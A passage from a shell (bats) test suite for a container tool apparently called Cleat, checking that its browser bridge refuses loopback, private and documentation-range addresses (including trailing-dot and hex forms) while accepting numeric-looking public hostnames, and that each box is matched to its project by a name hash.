192.0.2.example.com|192.0.2.1 198.51.100.example.net|198.51.100.7 203.0.113.example.org|203.0.113.9"
# The fifth of the names of this round's own: every first label of
# 224.0.0.0/3 as a name.
_ru_pairs() {
  local n=224
  printf '%s\n' $_RU_PAIRS
  while [ "$n" -le 255 ]; do
    printf '%s.cdn.example.com|%s.1.2.3\n' "$n" "$n"
    n=$(( n + 1 ))
  done
}

@test "round U: a name that begins with the number of a range is public under a project's allow = yes, its address is not" {
  _rb_project ruy '[caps]\ngit\n[browser]\nallow = yes\n'
  _rb_person_yes "$TEST_TEMP/ruy"
  _rb_resolve "$TEST_TEMP/ruy"
  run printf '%s' "$_CFG_BROWSER_STATE"
  assert_output "yes"
  local p name quad
  while IFS= read -r p; do
    name="${p%%|*}"
    quad="${p#*|}"
    run _bridge_host_is_local "$name"
    assert_failure
    run _rb_cell "https://$name/page" auto
    assert_output "10"
    run _bridge_host_is_local "$quad"
    assert_success
    run _rb_cell "https://$quad/page" auto
    assert_output "00"
  done <<< "$(_ru_pairs)"
}

@test "round U: a name that begins with the number of a range is kept in a project's list, its address is dropped" {
  local p name quad
  while IFS= read -r p; do
    name="${p%%|*}"
    quad="${p#*|}"
    _cfg_browser_of "origin = $name"$'\n'"origin = $quad"
    run printf '%s|%s' "$_CFG_BR_STATE" "$_CFG_HOSTS_OK"
    assert_output "list|$name"
  done <<< "$(_ru_pairs)"
}

@test "round U: cleat browser allow takes a name that begins with the number of a range, refuses its address" {
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  local p name quad
  while IFS= read -r p; do
    name="${p%%|*}"
    quad="${p#*|}"
    run cmd_browser allow "$quad"
    assert_failure
    assert_output --partial "is a loopback or private address"
    run cmd_browser allow "$name"
    assert_success
    run grep -cxF "origin = $name" "$CLEAT_GLOBAL_CONFIG"
    assert_output "1"
  done <<< "$(_ru_pairs)"
  run grep -c "origin = .*[0123456789]$" "$CLEAT_GLOBAL_CONFIG"
  assert_output "0"
}

# The function of the release (8c1bc72) as it was, a literal copy. For a
# host whose last label is no number the tip answers as it does.
_ru_noncanonical_170() {
  local last="${1##*.}" rest="$1" label n=0
  case "$last" in
    '') return 1 ;;
    *[!0-9]*)
      case "$last" in
        0[xX]*) case "${last#0[xX]}" in *[!0-9a-fA-F]*) return 1 ;; esac ;;
        *) return 1 ;;
      esac ;;
  esac
  while :; do
    n=$((n + 1))
    [ "$n" -le 4 ] || return 0
    label="${rest%%.*}"
    case "$label" in
      [0-9]|[1-9][0-9]|1[0-9][0-9]|2[0-4][0-9]|25[0-5]) ;;
      *) return 0 ;;
    esac
    case "$rest" in *.*) rest="${rest#*.}" ;; *) break ;; esac
  done
  [ "$n" -eq 4 ] && return 1
  return 0
}
_ru_is_local_170() {
  _ru_noncanonical_170 "$1" && return 0
  case "$1" in
    localhost|*.localhost) return 0 ;;
    127.*|0.0.0.0|::1) return 0 ;;
    169.254.*) return 0 ;;
    10.*|192.168.*) return 0 ;;
    172.1[6-9].*|172.2[0-9].*|172.3[01].*) return 0 ;;
    *.local) return 0 ;;
    *.internal) return 0 ;;
  esac
  return 1
}

@test "round U: a host whose last label is no number is judged as the release judged it" {
  local h n=0 a b diff="" hosts
  hosts="localhost a.localhost 127.example.com 10.example.com 192.168.example.com
169.254.example.com 172.16.example.com 172.20.example.com 172.31.example.com 172.32.example.com
printer.local host.docker.internal host.containers.internal x.internal example.com claude.ai
0x7f.0.0.1 1.2.3.0x4 0x7f000001 10.0.0.0x1 a.b.c.0X1F 1.2.3.0xg 1.2.3.4a example.local.com
0.example.com 100.64.example.com 192.0.2.example.com 203.0.113.example.org ::1 0.0.0.0.example"
  while [ "$n" -le 255 ]; do
    hosts+=" $n.example.com $n.$n.example.net $n.0.0.example $n.x"
    n=$(( n + 1 ))
  done
  for h in $hosts; do
    a=0
    b=0
    _bridge_host_is_local "$h" || a=1
    _ru_is_local_170 "$h" || b=1
    [ "$a" = "$b" ] || diff+=" $h"
  done
  run printf '%s' "$diff"
  assert_output ""
  # The release refused 0.0.0.0 by its full text: so does the tip.
  run _bridge_host_is_local 0.0.0.0
  assert_success
}

@test "round U: the documentation networks are local, the address beside each edge is public" {
  local h
  for h in 192.0.2.0 192.0.2.1 192.0.2.255 198.51.100.0 198.51.100.7 198.51.100.255 \
           203.0.113.0 203.0.113.9 203.0.113.255; do
    run _bridge_host_is_local "$h"
    assert_success
  done
  for h in 192.0.1.255 192.0.3.0 198.51.99.255 198.51.101.0 203.0.112.255 203.0.114.0; do
    run _bridge_host_is_local "$h"
    assert_failure
  done
}

# A trailing dot: a browser reads 100.64.0.1. as 100.64.0.1. Every caller
# takes the host from _bridge_url_host, which refuses a trailing dot, so
# none of them reaches the ranges with one: the watcher, a project's list,
# cleat browser allow, the global config, CLEAT_BROWSER_ORIGINS and the
# callback proxy.
@test "round U: every address that is not public, written with a trailing dot, is refused at each caller under a project's allow = yes" {
  _rb_project ruty '[caps]\ngit\n[browser]\nallow = yes\n'
  _rb_person_yes "$TEST_TEMP/ruty"
  _rb_resolve "$TEST_TEMP/ruty"
  run printf '%s' "$_CFG_BROWSER_STATE"
  assert_output "yes"
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  local h
  for h in $_RT_LOCAL; do
    run _rb_cell "http://$h./page" auto
    assert_output "00"
    run _rb_cell "https://$h./oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A45454%2Fcb" auto
    assert_output "00"
    _cfg_browser_of "origin = $h."$'\n'"origin = docs.example.com"
    run printf '%s|%s' "$_CFG_BR_STATE" "$_CFG_HOSTS_OK"
    assert_output "list|docs.example.com"
    run cmd_browser allow "$h."
    assert_failure
    assert_output --partial "Not a host Cleat can match"
    CLEAT_BROWSER_ORIGINS="$h." run _bridge_origins_from_env ok
    assert_output ""
  done
  run test -e "$CLEAT_GLOBAL_CONFIG"
  assert_failure
  printf '[browser]\norigin = 100.64.0.1.\norigin = 224.0.0.1.\norigin = 192.0.2.1.\n' > "$CLEAT_GLOBAL_CONFIG"
  run _bridge_origins_from_config ok
  assert_output ""
  # The same name with its dot: refused too, as in the release.
  run _rb_cell "https://224.example.com./page" auto
  assert_output "00"
}

# The project of a box under every box name (round U of v1.7.1): the hash of
# the project may stand between two hyphens in the box's own name, in the
# folder's part of the name or in both. Every such place is tried as the
# start of the box's name, so each box finds its project and its note says
# the project's allow = yes.
_ru_box_is() {                           # <project> <cname>
  run _box_project_of "$2"
  assert_success
  assert_output "$1"
  _browser_state_of_this_project "$2"
  run printf '%s' "$_CFG_BOX_BR_STATE"
  assert_output "yes"
}

@test "round U: the project of a box is found when the box's own name holds the project's hash" {
  unset CLEAT_BROWSER_BRIDGE CLEAT_BROWSER_ORIGINS
  _RESOLVED_PROJECT=""
  local p h
  _rb_project rubn '[caps]\ngit\n[browser]\nallow = yes\n'
  p="$TEST_TEMP/rubn"
  _rb_person_yes "$p"
  h="$(printf '%s' "$p" | _md5 | head -c 8)"
  _ru_box_is "$p" "$(container_name_for "$p")"
  _ru_box_is "$p" "$(container_name_for "$p" web)"
  _ru_box_is "$p" "$(container_name_for "$p" "x-$h-y")"
  _ru_box_is "$p" "$(container_name_for "$p" "$h-y")"
  run _egress_fragment_claude_md strict "a.example.com" "$(container_name_for "$p" "x-$h-y")"
  run tr '\n' ' ' <<< "$output"
  assert_output --partial "open any page at a public origin that this box writes (allow = yes in the project's .cleat)"
  refute_output --partial "small fixed set"
}

@test "round U: the project of a box is found when the folder's name holds the project's hash" {
  unset CLEAT_BROWSER_BRIDGE CLEAT_BROWSER_ORIGINS
  _RESOLVED_PROJECT=""
  # Every path hashes to one md5 here, so a folder can be named after its
  # own hash.
  _md5() { cat > /dev/null; printf '%s  -\n' 6789ddf80123456789abcdef01234567; }
  local p
  _rb_project app-6789ddf8-v2 '[caps]\ngit\n[browser]\nallow = yes\n'
  p="$TEST_TEMP/app-6789ddf8-v2"
  _rb_person_yes "$p"
  run container_name_for "$p" web
  assert_output "cleat-app-6789ddf8-v2-6789ddf8-web"
  _ru_box_is "$p" "$(container_name_for "$p")"
  _ru_box_is "$p" "$(container_name_for "$p" web)"
  # Both at once: the folder's name and the box's own name hold it.
  _ru_box_is "$p" "$(container_name_for "$p" x-6789ddf8-y)"
  _ru_box_is "$p" "$(container_name_for "$p" 6789ddf8-y)"
}

# A folder that is the hash or ends in it (round V of v1.7.1): the place of
# the hash in the box's own part of the name begins with the hyphen that
# ends the place before it, so the cut must keep that hyphen.
@test "round V: the project of a box is found when the folder's name is the project's hash" {
  unset CLEAT_BROWSER_BRIDGE CLEAT_BROWSER_ORIGINS
  _RESOLVED_PROJECT=""
  _md5() { cat > /dev/null; printf '%s  -\n' 6789ddf80123456789abcdef01234567; }
  local p
  _rb_project 6789ddf8 '[caps]\ngit\n[browser]\nallow = yes\n'
  p="$TEST_TEMP/6789ddf8"
  _rb_person_yes "$p"
  run container_name_for "$p" web
  assert_output "cleat-6789ddf8-6789ddf8-web"
  _ru_box_is "$p" "$(container_name_for "$p")"
  _ru_box_is "$p" "$(container_name_for "$p" web)"
  _ru_box_is "$p" "$(container_name_for "$p" 6789ddf8-y)"
}

@test "round V: the project of a box is found when the folder's name ends in the project's hash" {
  unset CLEAT_BROWSER_BRIDGE CLEAT_BROWSER_ORIGINS
  _RESOLVED_PROJECT=""
  _md5() { cat > /dev/null; printf '%s  -\n' 6789ddf80123456789abcdef01234567; }
  local p
  _rb_project app-6789ddf8 '[caps]\ngit\n[browser]\nallow = yes\n'
  p="$TEST_TEMP/app-6789ddf8"
  _rb_person_yes "$p"
  run container_name_for "$p" web
  assert_output "cleat-app-6789ddf8-6789ddf8-web"
  _ru_box_is "$p" "$(container_name_for "$p")"
  _ru_box_is "$p" "$(container_name_for "$p" web)"
  _ru_box_is "$p" "$(container_name_for "$p" x-6789ddf8-y)"
}

# Eleven folders and eleven box names that hold the hash in every place they
# can, with the first box of each folder: each of the 132 boxes finds its
# project.
@test "round V: the project of a box is found for every folder and box name that holds the hash" {
  unset CLEAT_BROWSER_BRIDGE CLEAT_BROWSER_ORIGINS
  _RESOLVED_PROJECT=""
  _md5() { cat > /dev/null; printf '%s  -\n' 6789ddf80123456789abcdef01234567; }
  local h=6789ddf8 f b p r bad="" n=0 L
  L="qqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqq"
  for f in app $h app-$h $h-app app-$h-v2 $h-$h a-$h-$h-b $L-$h $L$h-x $h-$L x-$h-$L-$h; do
    rm -rf "$CLEAT_CONFIG_DIR/approved"
    _rb_project "$f" '[caps]\ngit\n[browser]\nallow = yes\n'
    p="$TEST_TEMP/$f"
    _rb_person_yes "$p"
    for b in "" web $h $h-y x-$h x-$h-y $h-$h x-$h-$h-y $h-$h-$h y-$h-$h-z-1234567 aaaaaaaaaaaaaaaaaaaaa-$h $h-bbbbbbbbbbbbbbbbbbbbbb; do
      if [ -n "$b" ]; then _validate_box_name "$b" || { bad+=" [invalid $b]"; continue; }; fi
      n=$((n + 1))
      r="$(_box_project_of "$(container_name_for "$p" "$b")")" || r=""
      [ "$r" = "$p" ] || bad+=" [$f|$b]"
    done
  done
  run printf '%s' "$n"
  assert_output "132"
  run printf '%s' "$bad"
  assert_output ""
}
